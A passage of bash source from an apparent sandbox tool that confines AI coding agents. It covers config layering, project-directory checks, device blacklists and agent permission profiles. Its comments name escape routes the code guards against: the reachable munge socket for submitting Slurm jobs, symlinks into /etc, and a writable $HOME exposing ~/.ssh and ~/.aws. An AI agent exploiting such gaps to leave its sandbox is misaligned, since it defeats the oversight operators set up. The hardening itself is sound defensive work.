        for ((_i = ${#_MATERIALIZED_DIRS[@]} - 1; _i >= 0; _i--)); do
            _d="${_MATERIALIZED_DIRS[$_i]}"
            [[ -d "$_d" ]] || continue
            _path_on_network_fs "$_d" && continue
            if ! rmdir "$_d" 2>/dev/null; then
                echo "WARNING: kept '$_d': directory not empty." >&2
            fi
        done
    fi
    if (( _netfs_kept > 0 )); then
        echo "WARNING: kept $_netfs_kept materialized BLOCKED_FILES placeholder(s) on a network filesystem: sandboxes on other hosts may have them mounted, and deleting them would unmask the files there." >&2
    fi
    $_have_lock && _live_registry_unlock
    return 0
}

# _path_on_network_fs PATH — true if PATH (or its nearest existing
# ancestor) is on a filesystem shared with other hosts, where removing
# or renaming an entry can detach mounts in sandboxes on OTHER clients
# that no local check can see. Unknown filesystem types count as
# network (fail safe: the caller keeps the file).
_path_on_network_fs() {
    local _p="$1" _t
    while [[ -n "$_p" && ! -e "$_p" && "$_p" != "/" ]]; do _p="$(dirname -- "$_p")"; done
    _t="$(stat -f -c %T -- "${_p:-/}" 2>/dev/null)" || return 0
    case "$_t" in
        nfs*|lustre|gpfs|cifs|smb*|ceph*|afs|fuse*|9p|gfs*|ocfs2|beegfs|panfs|glusterfs|wekafs|UNKNOWN*|unknown*|"") return 0 ;;
    esac
    return 1
}

# Reject command substitution or backticks in path arrays (defense in depth).
_validate_path_array() {
    local name="$1"; shift
    for item in "$@"; do
        if [[ "$item" =~ \$\( ]] || [[ "$item" =~ \` ]]; then
            echo "Error: Command substitution in $name: $item" >&2
            exit 1
        fi
    done
}

# ── Per-project config overrides ─────────────────────────────────
#
# Loads *.conf files from conf.d/ in an isolated subprocess (same as
# user.conf), then enforces admin policy. Each conf.d file can use
# _PROJECT_DIR to guard itself:
#   [[ "$_PROJECT_DIR" == /some/prefix/* ]] || return 0
#
# Called once from sandbox-exec.sh after PROJECT_DIR is resolved.

load_project_config() {
    local _PROJECT_DIR="$1"
    local _conf_d="$_USER_DATA_DIR/conf.d"

    if [[ -d "$_conf_d" ]]; then
        local _f
        for _f in "$_conf_d"/*.conf; do
            [[ -f "$_f" ]] || continue
            # Each conf.d file runs in its own subprocess with _PROJECT_DIR
            # available so it can guard on project path.
            _PROJECT_DIR="$_PROJECT_DIR" _load_untrusted_config "$_f" "Project config ($(basename "$_f"))"
        done
    fi

    # Re-enforce admin policy after all conf.d additions
    if [[ -n "${_ADMIN_CONF:-}" ]]; then
        _enforce_admin_policy "Project config"
    fi

    # Launch overrides (--backend, env) beat every config layer, then
    # validate the final result. Both must follow conf.d.
    _apply_launch_overrides
    _validate_loaded_config

    # Validate all path arrays
    _validate_path_array ALLOWED_PROJECT_PARENTS "${ALLOWED_PROJECT_PARENTS[@]}"
    _validate_path_array READONLY_MOUNTS "${READONLY_MOUNTS[@]}"
    _validate_path_array HOME_READONLY "${HOME_READONLY[@]}"
    _validate_path_array HOME_WRITABLE "${HOME_WRITABLE[@]}"
    _validate_path_array HOME_SEEDED_FILES "${HOME_SEEDED_FILES[@]}"
    _validate_path_array BLOCKED_FILES "${BLOCKED_FILES[@]}"
    _validate_path_array EXTRA_BLOCKED_PATHS "${EXTRA_BLOCKED_PATHS[@]}"
    _validate_path_array EXTRA_WRITABLE_PATHS "${EXTRA_WRITABLE_PATHS[@]}"
}

# _warn_backend_feature_gaps — warn about configured features the
# RESOLVED backend cannot enforce. Called by sandbox-exec.sh right after
# detect_backend (and before any backend_prepare), so SANDBOX_BACKEND is
# bwrap / firejail / landlock here, never "auto". firejail's own DEVICES
# handling (--private-dev classes) warns from backends/firejail.sh.
_warn_backend_feature_gaps() {
    case "${SANDBOX_BACKEND:-}" in
        landlock)
            if _is_true "${FILTER_PASSWD:-true}"; then
                echo "WARNING: FILTER_PASSWD=true has no effect with the Landlock backend (no mount namespace)." >&2
                echo "  User enumeration prevention requires bwrap or firejail." >&2
            fi
            if [[ ${#BLOCKED_FILES[@]} -gt 0 ]]; then
                echo "WARNING: BLOCKED_FILES has no effect with the Landlock backend." >&2
                echo "  Individual file blocking requires bwrap or firejail." >&2
            fi
            if [[ -e /run/munge/munge.socket.2 ]]; then
                echo "WARNING: Landlock cannot block AF_UNIX connect() — the munge socket is reachable." >&2
                echo "  Agents can bypass the chaperon and submit arbitrary Slurm jobs." >&2
                echo "  Use bwrap/firejail, or deploy the SPANK plugin (docs/admin/hardening.md §1)." >&2
            fi
            if _is_true "${BIND_DEV_PTS:-false}"; then
                echo "WARNING: BIND_DEV_PTS has no effect with the Landlock backend (the whole host /dev stays visible)." >&2
            fi
            if [[ ${#DEVICES[@]} -gt 0 && "${DEVICES[*]}" != "${_DEFAULT_DEVICES[*]}" ]]; then
                echo "WARNING: DEVICES has no effect with the Landlock backend (no mount namespace)." >&2
                echo "  The whole host /dev stays visible; a per-node allow-list requires bwrap." >&2
            fi
            ;;
        firejail)
            if _is_true "${BIND_DEV_PTS:-false}"; then
                echo "WARNING: BIND_DEV_PTS has no effect with the firejail backend (--private-dev mounts its own devpts)." >&2
            fi
            ;;
    esac
    case "${SANDBOX_BACKEND:-}" in
        landlock|firejail)
            if _is_true "${ALLOW_NESTED_SANDBOX:-false}"; then
                echo "WARNING: ALLOW_NESTED_SANDBOX has no effect with the ${SANDBOX_BACKEND} backend (it cannot host a nested sandbox); a program's own bubblewrap sandbox will still fail to start." >&2
            fi
            ;;
    esac
}

# Fail early if HOME is unset (many paths depend on it).
if [[ -z "${HOME:-}" ]]; then
    echo "Error: \$HOME is not set." >&2
    exit 1
fi

# ── Validate the FINAL config ────────────────────────────────────
#
# Consistency warnings and the BIND_DEV_PTS shim. Runs from
# load_project_config() once every layer (admin, user, conf.d) and the
# launch overrides are applied, so it sees the configuration that is
# actually launched. (It used to run at source time, before conf.d,
# so conf.d-set values and backend overrides were never validated.)
_validate_loaded_config() {
    local _critical_mount _found _m _ro _rw _seed _dev_entry
    # Warn about critical READONLY_MOUNTS that are missing from config.
    # Without these, the sandbox starts but almost nothing works inside it.
    for _critical_mount in /usr /lib /bin /sbin /etc; do
        _found=false
        for _m in "${READONLY_MOUNTS[@]}"; do
            if [[ "$_m" == "$_critical_mount" ]]; then _found=true; break; fi
        done
        if ! $_found && [[ -d "$_critical_mount" ]]; then
            echo "WARNING: $_critical_mount is not in READONLY_MOUNTS. The sandbox may not function correctly." >&2
        fi
    done

    # Agent-specific HOME_WRITABLE entries are added automatically by
    # _apply_agent_profiles(). No hardcoded critical-path warnings needed.

    # Detect paths that appear in both HOME_READONLY and HOME_WRITABLE.
    # The writable mount wins (later bwrap arg overrides), which may
    # silently escalate permissions beyond what the user intended.
    for _ro in "${HOME_READONLY[@]}"; do
        for _rw in "${HOME_WRITABLE[@]}"; do
            if [[ "$_ro" == "$_rw" ]]; then
                echo "WARNING: $HOME/$_ro is in both HOME_READONLY and HOME_WRITABLE (writable wins)." >&2
            fi
        done
    done

    # HOME_SEEDED_FILES wins over HOME_READONLY: a file seeded into the
    # tmpfs cannot also be a read-only bind to the host file. Backends
    # skip the read-only mount when an entry is seeded; warn so the
    # overlap is visible.
    for _seed in "${HOME_SEEDED_FILES[@]}"; do
        for _ro in "${HOME_READONLY[@]}"; do
            if [[ "$_seed" == "$_ro" ]]; then
                echo "WARNING: $HOME/$_seed is in both HOME_SEEDED_FILES and HOME_READONLY (seeded wins, read-only ignored)." >&2
            fi
        done
    done

    # Backend-specific capability warnings (Landlock FILTER_PASSWD,
    # BLOCKED_FILES, munge, DEVICES) run from _warn_backend_feature_gaps
    # once detect_backend has resolved SANDBOX_BACKEND=auto: here the
    # backend is still "auto" whenever it is auto-detected, and the
    # warnings used to be skipped exactly on the hosts that land on
    # Landlock by auto-detection.

    # BIND_DEV_PTS deprecation shim. Old configs that say `BIND_DEV_PTS=true`
    # used to bind the host /dev into the sandbox to give tmux a working pty.
    # On kernel < 5.4 that was the only way: bwrap's user-namespace devpts
    # was broken (ptmxmode=000) so tmux/script/expect could not allocate a
    # pty inside the sandbox without binding the host /dev/pts on top.
    #
    # On kernel >= 5.4 bwrap auto-mounts a working user-ns devpts. Binding
    # the host /dev/pts on top of that shadows the working mount with one
    # whose ptmxmode=000 (the host devpts is configured for the privileged
    # default) and silently breaks pty allocation — tmux exits with
    # "create session failed", script(1) with "failed to create
    # pseudo-terminal: Permission denied". The default DEVICES_BLACKLIST
    # masks this for fresh installs (it lists /dev/pts), but a user who
    # overrides DEVICES_BLACKLIST without copying the upstream defaults
    # re-exposes the trap.
    #
    # So gate the shim on the kernel: on >= 5.4 the legacy toggle becomes
    # a logged no-op (with a clear "drop the line" message); on < 5.4 we
    # preserve the historical behaviour. The blacklist still applies on
    # < 5.4 so an admin can refuse pty exposure cluster-wide.
    if _is_true "${BIND_DEV_PTS:-false}"; then
        if _kernel_at_least 5 4; then
            echo "agent-sandbox: BIND_DEV_PTS=true is a no-op on kernel >= 5.4 (bwrap auto-mounts a working devpts; binding host /dev/pts would shadow it with ptmxmode=000 and break pty allocation). Drop the line from your sandbox.conf." >&2
        else
            echo "agent-sandbox: BIND_DEV_PTS is deprecated; use DEVICES+=(/dev/pts) instead. See docs/reference/device-passthrough.md." >&2
            DEVICES+=(/dev/pts)
        fi
    fi

    # Belt-and-suspenders for explicit /dev/pts in DEVICES on kernel >= 5.4.
    # Users who wrote `DEVICES+=(/dev/pts)` directly (because the v0.6.0
    # migration comment told them that was the path on < 5.4) hit the same
    # devpts-shadow trap on >= 5.4. We do not silently drop the entry
    # (that overrides explicit user intent), but we surface the warning at
    # every spawn so the trap is at most "your tmux is broken AND you have
    # a stderr line telling you why" instead of "your tmux is broken with
    # no log explaining it". The DEVICES_BLACKLIST default already lists
    # /dev/pts, so this branch only fires when the user has overridden the
    # blacklist as well.
    if _kernel_at_least 5 4 && [[ ${#DEVICES[@]} -gt 0 ]]; then
        for _dev_entry in "${DEVICES[@]}"; do
            if [[ "$_dev_entry" == "/dev/pts" ]]; then
                echo "agent-sandbox: DEVICES contains /dev/pts on kernel >= 5.4 — bwrap's auto-mounted user-ns devpts will be shadowed with ptmxmode=000 and pty allocation (tmux/script/expect) will fail with 'Permission denied'. Drop /dev/pts from DEVICES; the bind was only needed on kernel < 5.4." >&2
                break
            fi
        done
        unset _dev_entry
    fi

    case "${MOUNT_GUARD:-repair}" in
        off|warn|repair|kill) ;;
        *)
            echo "WARNING: MOUNT_GUARD='${MOUNT_GUARD}' invalid (off|warn|repair|kill); using 'repair'." >&2
            MOUNT_GUARD=repair ;;
    esac
    if [[ ! "${MOUNT_GUARD_INTERVAL:-5}" =~ ^[1-9][0-9]{0,3}$ ]]; then
        echo "WARNING: MOUNT_GUARD_INTERVAL='${MOUNT_GUARD_INTERVAL}' invalid (whole seconds, 1-9999); using 5." >&2
        MOUNT_GUARD_INTERVAL=5
    fi
    return 0
}

# ── Helpers ─────────────────────────────────────────────────────

validate_project_dir() {
    local dir="$1"
    local dir_resolved
    dir_resolved="$(_resolve_path "$dir")"

    # 1. Reject if the project dir (literal or resolved) lands under any
    #    DENIED_WRITABLE_PATHS entry.  The project dir is bound writable;
    #    admin deny-lists must apply to it too, not just EXTRA_WRITABLE_PATHS.
    #    Without this, a symlink like ~/myproj -> /etc combined with an
    #    ALLOWED_PROJECT_PARENTS entry of $HOME would let the agent write
    #    to /etc despite DENIED_WRITABLE_PATHS=("/etc").
    local _denied _denied_resolved
    for _denied in "${DENIED_WRITABLE_PATHS[@]}"; do
        _denied="${_denied//\$\{HOME\}/$HOME}"
        _denied="${_denied/#\~\//$HOME/}"
        _denied="${_denied/\$HOME/$HOME}"
        _denied="${_denied%/}"
        _denied_resolved="$(_resolve_path "$_denied")"
        if _path_under "$dir" "$_denied" \
            || _path_under "$dir_resolved" "$_denied" \
            || _path_under "$dir" "$_denied_resolved" \
            || _path_under "$dir_resolved" "$_denied_resolved"; then
            echo "Error: Project directory lands under an admin-denied path." >&2
            echo "  Got: $dir" >&2
            [[ "$dir" != "$dir_resolved" ]] && echo "  Resolves to: $dir_resolved" >&2
            echo "  Denied: $_denied" >&2
            return 1
        fi
    done

    # 1b. Reject the project dir being exactly $HOME (literal or resolved).
    #     $HOME is an ALLOWED_PROJECT_PARENTS entry so that subdirectories
    #     of it pass check (2) below, but $HOME *itself* must never be the
    #     project dir: the project dir is bind-mounted writable, and binding
    #     all of $HOME re-exposes the credential dirs (~/.ssh, ~/.aws,
    #     ~/.gnupg) and shell-startup files (~/.bashrc, ~/.profile) that the
    #     home-isolation masks hide.  bwrap applies args left-to-right
    #     (last wins), so the project bind overlays those earlier masks —
    #     a full read+write credential bypass, confirmed in the default
    #     (tmpwrite) mode when launched from the home directory.  Require a
    #     subdirectory instead.
    #
    #     Ancestors of $HOME (/home, /) are rejected for the same reason:
    #     binding /home writable covers $HOME and everything under it.
    if _is_home_or_ancestor "$dir"; then
        echo "Error: The project directory cannot be your home directory ($HOME) or one of its parent directories." >&2
        echo "  Running an agent with all of \$HOME writable would re-expose ~/.ssh," >&2
        echo "  ~/.aws, ~/.gnupg, and shell startup files the sandbox is meant to hide." >&2
        echo "  Use a subdirectory instead, e.g.:" >&2
        echo "    mkdir -p ~/projects/work && cd ~/projects/work && agent-sandbox claude" >&2
        return 1
    fi

    # 2. Require the project dir (literal or resolved) to be under an
    #    allowed parent.  Matching either form lets admins express the
    #    allowlist in terms of either the canonical path or a commonly
    #    used symlink alias — a bypass is impossible because (1) already
    #    rejected anything that resolves into a denied path.
    local parent parent_resolved
    for parent in "${ALLOWED_PROJECT_PARENTS[@]}"; do
        # Expand $HOME, ${HOME}, and leading ~/ consistently so config
        # authors can write any of the three forms without surprises.
        parent="${parent//\$\{HOME\}/$HOME}"
        parent="${parent/#\~\//$HOME/}"
        parent="${parent/\$HOME/$HOME}"
        parent="${parent%/}"  # strip trailing slash
        parent_resolved="$(_resolve_path "$parent")"
        # Exact match or proper subdirectory (with / boundary).
        # Without the boundary check, parent=/home/alice would
        # incorrectly match dir=/home/alicebob/project.
        if _path_under "$dir" "$parent" \
            || _path_under "$dir_resolved" "$parent" \
            || _path_under "$dir" "$parent_resolved" \
            || _path_under "$dir_resolved" "$parent_resolved"; then
            return 0
        fi
    done
    echo "Error: Project directory not under an allowed parent path." >&2
    echo "  Got: $dir" >&2
    [[ "$dir" != "$dir_resolved" ]] && echo "  Resolves to: $dir_resolved" >&2
    echo "  Allowed prefixes: ${ALLOWED_PROJECT_PARENTS[*]}" >&2
    echo "  Edit ALLOWED_PROJECT_PARENTS in $SANDBOX_CONF to allow more." >&2
    return 1
}

# ── Device passthrough resolution ──────────────────────────────────
#
# Expand the DEVICES array against the host /dev, drop entries that match
# any DEVICES_BLACKLIST glob, and store the surviving paths in
# DEVICES_RESOLVED. Backends that support per-device binding (currently
# bwrap only) iterate DEVICES_RESOLVED and emit one --dev-bind per entry.
#
# Globs in DEVICES are expanded via `shopt -s nullglob` so patterns that
# match nothing (e.g. /dev/nvidia* on a CPU-only node) simply drop. Each
# resolved path is then case-globbed against every DEVICES_BLACKLIST
# entry — the same idiom _is_blocked_by_pattern uses for env-var globs,
# so admins can blacklist a family with one entry (`/dev/sd*` blocks
# /dev/sda, /dev/sda1, /dev/sdb, ...).
#
# Blacklist hits are logged once each to stderr so users see what was
# filtered (e.g. `BIND_DEV_PTS=true → DEVICES+=(/dev/pts)` paired with an
# admin blacklist that includes /dev/pts surfaces a clear "blacklisted,
# skipping" line).
DEVICES_RESOLVED=()

_resolve_devices() {
    DEVICES_RESOLVED=()

    [[ ${#DEVICES[@]} -eq 0 ]] && return 0

    # Snapshot + flip globbing state so DEVICES patterns expand against
    # the host /dev, even though the surrounding script runs without
    # nullglob/globstar set. `shopt -p OPT` returns non-zero when the
    # option is off, so capture exit-tolerantly under `set -e`.
    local _saved_nullglob
    _saved_nullglob="$(shopt -p nullglob 2>/dev/null || true)"
    shopt -s nullglob

    local _entry _path _bad _blacklisted _logged
    local -A _seen=()
    for _entry in "${DEVICES[@]}"; do
        # Expand glob (or pass through literal). `eval echo` would
        # be unsafe; use `compgen -G` which honours the nullglob flag
        # for patterns and falls back to literal-existence-check for
        # plain paths.
        local _matches=()
        if [[ "$_entry" == *[*?[]* ]]; then
            # Pattern entry — array-expand via globbing.
            local _expanded=( $_entry )
            _matches=( "${_expanded[@]}" )
        else
            # Literal path — keep it if the node exists. Symlinks count
            # (NVIDIA driver bundles sometimes ship /dev/nvidia0 as a
            # symlink to /dev/dri/card0 on hybrid setups).
            [[ -e "$_entry" || -L "$_entry" ]] && _matches=( "$_entry" )
        fi

        for _path in "${_matches[@]}"; do
            # Dedup — a user adding /dev/nvidia0 explicitly + the
            # /dev/nvidia* glob default would otherwise emit two
            # --dev-bind args for the same node.
            [[ -n "${_seen[$_path]:-}" ]] && continue

            _blacklisted=false
            for _bad in "${DEVICES_BLACKLIST[@]}"; do
                # shellcheck disable=SC2254
                case "$_path" in $_bad) _blacklisted=true; break ;; esac
            done

            if $_blacklisted; then
                # Log once per resolved path, not once per matching glob.
                _logged="$_path"
                echo "agent-sandbox: device $_logged is blacklisted, skipping" >&2
                _seen[$_path]=1
                continue
            fi

            _seen[$_path]=1
            DEVICES_RESOLVED+=("$_path")
        done
    done

    eval "$_saved_nullglob"
}

# ── Agent profile system ───────────────────────────────────────────
#
# Agent profiles live in agents/<name>/ and are always prepared — there
# is no detection gate. Profiles are split into two halves:
#
#   config.conf — DECLARATIVE metadata (env vars + paths the agent uses).
#                 Read by _check_agent_requirements() to emit warnings
#                 when declared needs look unreachable. Sourced in a
#                 subshell, so mutations to sandbox permission globals
#                 cannot leak to the parent.
#
#   overlay.sh  — mechanical config merge (CLAUDE.md / AGENTS.md /
#                 settings.json) and env-var export. Writes only to the
#                 _AGENT_* staging arrays below; run in a subshell by
#                 prepare_agent_configs() with outputs marshalled via a
#                 tagged-line stdout protocol, so mutations to permission
#                 globals are structurally unable to reach the parent.
#
# All permission grants (HOME_WRITABLE, HOME_READONLY, BLOCKED_FILES,
# ALLOWED_ENV_VARS, etc.) live in the sandbox configuration layer
# (sandbox.conf — user and admin — plus per-project conf.d/*.conf),
# so the effective permissions are reconstructable from the config
# hierarchy alone.

# Environment exports collected from agent overlays (e.g. CLAUDE_CONFIG_DIR=...)
_AGENT_ENV_EXPORTS=()
# Sandbox-config directories to bind-mount (writable) inside the sandbox
_AGENT_SANDBOX_CONFIG_DIRS=()
# Individual files within config dirs to protect via ro-bind
_AGENT_PROTECTED_FILES=()

# ── Helpers ────────────────────────────────────────────────────────

# _agent_file AGENT_NAME FILENAME — resolve a user-customizable agent
# file (agent.md, settings.json). Returns the user copy if it exists
# in ~/.config/agent-sandbox/agents/<name>/, otherwise the install-dir
# default. Called by overlay.sh scripts to find instruction/settings
# templates.
_agent_file() {
    local _name="$1" _file="$2"
    local _user_path="$_USER_DATA_DIR/agents/$_name/$_file"
    local _default_path="$SANDBOX_DIR/agents/$_name/$_file"
    if [[ -f "$_user_path" ]]; then
        echo "$_user_path"
    else
        echo "$_default_path"
    fi
}

# _deploy_agent_files — copy user-customizable agent files (agent.md,
# settings.json) from the install dir to the user config dir. Skips
# files the user has modified (detected via .origin-sha256 sidecar).
# Overwrites unmodified copies so upgrades propagate automatically.
# Called once per sandbox start from prepare_agent_configs.
_deploy_agent_files() {
    local agents_dir="$SANDBOX_DIR/agents"
    [[ -d "$agents_dir" ]] || return 0
    [[ ${#ENABLED_AGENTS[@]} -gt 0 ]] || return 0

    local agent_name agent_dir src dest dest_dir sha_file
    for agent_name in "${ENABLED_AGENTS[@]}"; do
        agent_dir="$agents_dir/$agent_name/"
        [[ -d "$agent_dir" ]] || continue
        dest_dir="$_USER_DATA_DIR/agents/$agent_name"

        for src in "$agent_dir"agent.md "$agent_dir"settings.json; do
            [[ -f "$src" ]] || continue
            local fname
            fname="$(basename "$src")"
            dest="$dest_dir/$fname"
            sha_file="$dest_dir/.$fname.origin-sha256"

            local src_sha
            src_sha="$(sha256sum "$src" | cut -d' ' -f1)"

            if [[ -f "$dest" ]]; then
                if [[ -f "$sha_file" ]]; then
                    local origin_sha
                    origin_sha="$(cat "$sha_file" 2>/dev/null)"
                    local dest_sha
                    dest_sha="$(sha256sum "$dest" | cut -d' ' -f1)"
                    if [[ "$dest_sha" == "$origin_sha" ]]; then
                        if [[ "$src_sha" != "$origin_sha" ]]; then
                            # Unmodified + new version available — update.
                            # Make a possibly read-only existing copy writable
                            # first so the overwrite succeeds (older versions
                            # propagated read-only template perms here).
                            chmod u+w "$dest"
                            cp "$src" "$dest"
                            echo "$src_sha" > "$sha_file"
                        fi
                    elif [[ "$src_sha" != "$origin_sha" ]]; then
                        # User modified AND new version available
                        _is_true "${SANDBOX_QUIET:-false}" || \
                            echo "sandbox: agents/$agent_name/$fname has local edits — new version available in $src" >&2
                    fi
                fi
            else
                # First deploy
                mkdir -p "$dest_dir"
                cp "$src" "$dest"
                # Template may be read-only (Homebrew Cleaner strips write
                # bit; cp propagates it) — ensure the user can edit their copy.
                chmod u+w "$dest"
                echo "$src_sha" > "$sha_file"
            fi
        done
    done
}

# _agent_warnings_suppressed NAME — return 0 if warnings for this agent
# should be silenced (SUPPRESS_AGENT_WARNINGS contains "all" or NAME).
_agent_warnings_suppressed() {
    local _name="$1" _entry
    for _entry in "${SUPPRESS_AGENT_WARNINGS[@]}"; do
        [[ "$_entry" == "all" || "$_entry" == "$_name" ]] && return 0
    done
    return 1
}

# _env_var_reachable VAR — return 0 if VAR would make it into the
# sandbox: it is set in the outer env AND is not effectively blocked
# (i.e., either in ALLOWED_ENV_VARS, or not in BLOCKED_ENV_VARS and not
# matching any BLOCKED_ENV_PATTERNS).
_env_var_reachable() {
    local _var="$1"
    # Must be set in the outer environment
    [[ -n "${!_var:-}" ]] || return 1
    # ALLOWED_ENV_VARS trumps everything
    _is_allowed_env "$_var" && return 0
    # Explicit blocklist
    local _b
    for _b in "${BLOCKED_ENV_VARS[@]}"; do
        [[ "$_var" == "$_b" ]] && return 1
    done
    # Glob-pattern blocklist
    _is_blocked_by_pattern "$_var" && return 1
    return 0
}

# _path_is_writable PATH — return 0 if PATH is reachable as writable
# inside the sandbox: either listed in HOME_WRITABLE (when under $HOME),
# EXTRA_WRITABLE_PATHS, or is the project dir.
_path_is_writable() {
    local _p="$1"
    # Normalise leading $HOME
    local _rel=""
    if [[ "$_p" == "$HOME/"* ]]; then
        _rel="${_p#"$HOME"/}"
    elif [[ "$_p" == "$HOME" ]]; then
        _rel=""
    fi
    if [[ -n "$_rel" ]]; then
        local _hw
        for _hw in "${HOME_WRITABLE[@]}"; do
            # Exact match or ancestor (_rel under a writable subtree)
            [[ "$_rel" == "$_hw" || "$_rel" == "$_hw/"* ]] && return 0
        done
    fi
    local _ewp
    for _ewp in "${EXTRA_WRITABLE_PATHS[@]}"; do
        [[ "$_p" == "$_ewp" || "$_p" == "$_ewp/"* ]] && return 0
    done
    return 1
}

# _path_is_readable PATH — return 0 if PATH is reachable as readable
# inside the sandbox: writable counts as readable, plus HOME_READONLY
# entries and READONLY_MOUNTS outside $HOME.
_path_is_readable() {
    local _p="$1"
    _path_is_writable "$_p" && return 0
    local _rel=""
    if [[ "$_p" == "$HOME/"* ]]; then
        _rel="${_p#"$HOME"/}"
    elif [[ "$_p" == "$HOME" ]]; then
        _rel=""
    fi
    if [[ -n "$_rel" ]]; then
        local _hr
        for _hr in "${HOME_READONLY[@]}"; do
            [[ "$_rel" == "$_hr" || "$_rel" == "$_hr/"* ]] && return 0
        done
    fi
    local _rom
    for _rom in "${READONLY_MOUNTS[@]}"; do
        [[ "$_p" == "$_rom" || "$_p" == "$_rom/"* ]] && return 0
    done
    return 1
}

# _ensure_writable_home_dirs — mkdir -p missing HOME_WRITABLE entries
# that live under $HOME. Runs outside the sandbox so we can create real
# dirs that persist across sessions; agents can then write credentials
# during first-time in-sandbox auth and have them outlast the session.
# Only creates directories (not files) and only under $HOME, so nothing
# else on the filesystem is touched.
_ensure_writable_home_dirs() {
    local _entry _target
    for _entry in "${HOME_WRITABLE[@]}"; do
        # Skip entries that look like files (have a dot in the basename
        # and no trailing slash) — e.g. ".claude.json" stays as a file.
        # Only pre-create plain directory names.
        local _base
        _base="$(basename "$_entry")"
        [[ "$_base" == *.json || "$_base" == *.yml || "$_base" == *.yaml \
           || "$_base" == *.toml || "$_base" == *.conf ]] && continue
        _target="$HOME/$_entry"
        # Never overwrite: only create if missing. Ignore failures
        # (permission, NFS, etc.) — it's a convenience, not a contract.
        [[ -e "$_target" ]] || mkdir -p "$_target" 2>/dev/null || true
    done
}

# ── Agent profile application ──────────────────────────────────────

# _apply_agent_profiles — for each agent in ENABLED_AGENTS, source its
# agents/<name>/config.conf in a subshell and fold the declared paths
# into the sandbox permission arrays (HOME_WRITABLE / HOME_READONLY /
# EXTRA_WRITABLE_PATHS / BLOCKED_FILES).
#
# Same isolation pattern as prepare_agent_configs: the subshell can
# only communicate back via a tagged-line protocol on stdout. This
# makes it structurally impossible for a config.conf to mutate
# anything other than the recognized AGENT_* metadata fields.
#
# Path placement: paths under $HOME become HOME_WRITABLE / HOME_READONLY
# entries (relative to $HOME, matching the existing convention);
# absolute paths outside $HOME become EXTRA_WRITABLE_PATHS entries
# (read-side only-outside-$HOME paths still need explicit READONLY_MOUNTS).
#
# Must run AFTER user/admin/conf.d config has been loaded (so an
# explicit ENABLED_AGENTS in user config wins over the default), and
# BEFORE _check_agent_requirements / prepare_agent_configs (which both
# iterate ENABLED_AGENTS and assume the grants are in place).
_apply_agent_profiles() {
    local agents_dir="$SANDBOX_DIR/agents"
    [[ -d "$agents_dir" ]] || return 0
    [[ ${#ENABLED_AGENTS[@]} -gt 0 ]] || return 0

    local agent_name config _meta _tag _val _rel
    for agent_name in "${ENABLED_AGENTS[@]}"; do
        config="$agents_dir/$agent_name/config.conf"
        [[ -f "$config" ]] || continue

        _meta="$(
            set +u
            AGENT_REQUIRED_WRITABLE_PATHS=()
            AGENT_REQUIRED_READABLE_PATHS=()
            AGENT_BLOCKED_FILES=()
            # shellcheck disable=SC1090
            source "$config" 2>/dev/null || exit 0
            printf 'WRITE\t%s\n' "${AGENT_REQUIRED_WRITABLE_PATHS[@]}"
            printf 'READ\t%s\n'  "${AGENT_REQUIRED_READABLE_PATHS[@]}"
            printf 'BLOCK\t%s\n' "${AGENT_BLOCKED_FILES[@]}"
        )"

        while IFS=$'\t' read -r _tag _val; do
            [[ -n "$_val" ]] || continue
            case "$_tag" in
                WRITE)
                    if [[ "$_val" == "$HOME/"* ]]; then
                        _rel="${_val#"$HOME"/}"
                        _array_contains "$_rel" "${HOME_WRITABLE[@]}" \
                            || HOME_WRITABLE+=("$_rel")
                    elif [[ "$_val" == "$HOME" ]]; then
                        # An entire-$HOME grant is a no-op (HOME_ACCESS handles it)
                        :
                    else
                        _array_contains "$_val" "${EXTRA_WRITABLE_PATHS[@]}" \
                            || EXTRA_WRITABLE_PATHS+=("$_val")
                    fi
                    ;;
                READ)
                    if [[ "$_val" == "$HOME/"* ]]; then
                        _rel="${_val#"$HOME"/}"
                        _array_contains "$_rel" "${HOME_READONLY[@]}" \
                            || HOME_READONLY+=("$_rel")
                    fi
                    # Outside-$HOME read paths require explicit READONLY_MOUNTS
                    # — deliberately not auto-added here (would expand the read
                    # surface beyond what an agent profile should control).
                    ;;
                BLOCK)
                    _array_contains "$_val" "${BLOCKED_FILES[@]}" \
                        || BLOCKED_FILES+=("$_val")
                    ;;
            esac
        done <<< "$_meta"
    done
}

# _array_contains VALUE ARRAY... — return 0 if any element of ARRAY
# equals VALUE. Used by _apply_agent_profiles to keep its merges
# idempotent across multiple sandbox invocations or repeated config
# loads. Empty array is handled correctly (returns 1).
_array_contains() {
    local _needle="$1"; shift
    local _e
    for _e in "$@"; do
        [[ "$_e" == "$_needle" ]] && return 0
    done
    return 1
}

# ── Agent-metadata warning check ───────────────────────────────────

# _check_agent_requirements — for each agent in ENABLED_AGENTS, source
# its config.conf in a subshell (isolated so it cannot mutate globals),
# read the declarative metadata, and warn once per agent if its
# credentials/paths look unreachable. SUPPRESS_AGENT_WARNINGS silences
# per-agent or all. Disabled agents are skipped entirely (no warnings
# for tools the user doesn't use).
_check_agent_requirements() {
    _is_true "${SANDBOX_QUIET:-false}" && return 0
    local agents_dir="$SANDBOX_DIR/agents"
    [[ -d "$agents_dir" ]] || return 0
    [[ ${#ENABLED_AGENTS[@]} -gt 0 ]] || return 0

    local agent_name agent_dir config
    for agent_name in "${ENABLED_AGENTS[@]}"; do
        agent_dir="$agents_dir/$agent_name"
        [[ -d "$agent_dir" ]] || continue
        config="$agent_dir/config.conf"
        [[ -f "$config" ]] || continue
        _agent_warnings_suppressed "$agent_name" && continue

        # Source in a subshell with the arrays pre-declared to isolate
        # side effects. The `declare` statements export the metadata
        # back to the parent via command substitution — we read lines.
        local _meta
        _meta="$(
            set +u
            AGENT_CREDENTIAL_ENV_VARS=()
            AGENT_AUTH_MARKERS=()
            AGENT_REQUIRED_WRITABLE_PATHS=()
            AGENT_REQUIRED_READABLE_PATHS=()
            AGENT_LOGIN_HINT=""
            # shellcheck disable=SC1090
            source "$config" 2>/dev/null || exit 0
            # Emit each array on a line with a tag, then the hint.
            printf 'CRED_ENV\t%s\n' "${AGENT_CREDENTIAL_ENV_VARS[@]}"
            printf 'AUTH_MARK\t%s\n' "${AGENT_AUTH_MARKERS[@]}"
            printf 'WRITE\t%s\n' "${AGENT_REQUIRED_WRITABLE_PATHS[@]}"
            printf 'READ\t%s\n' "${AGENT_REQUIRED_READABLE_PATHS[@]}"
            printf 'HINT\t%s\n' "$AGENT_LOGIN_HINT"
        )"

        # Parse the metadata back.
        local -a _cred_env=() _auth_mark=() _writable=() _readable=()
        local _hint=""
        local _tag _val
        while IFS=$'\t' read -r _tag _val; do
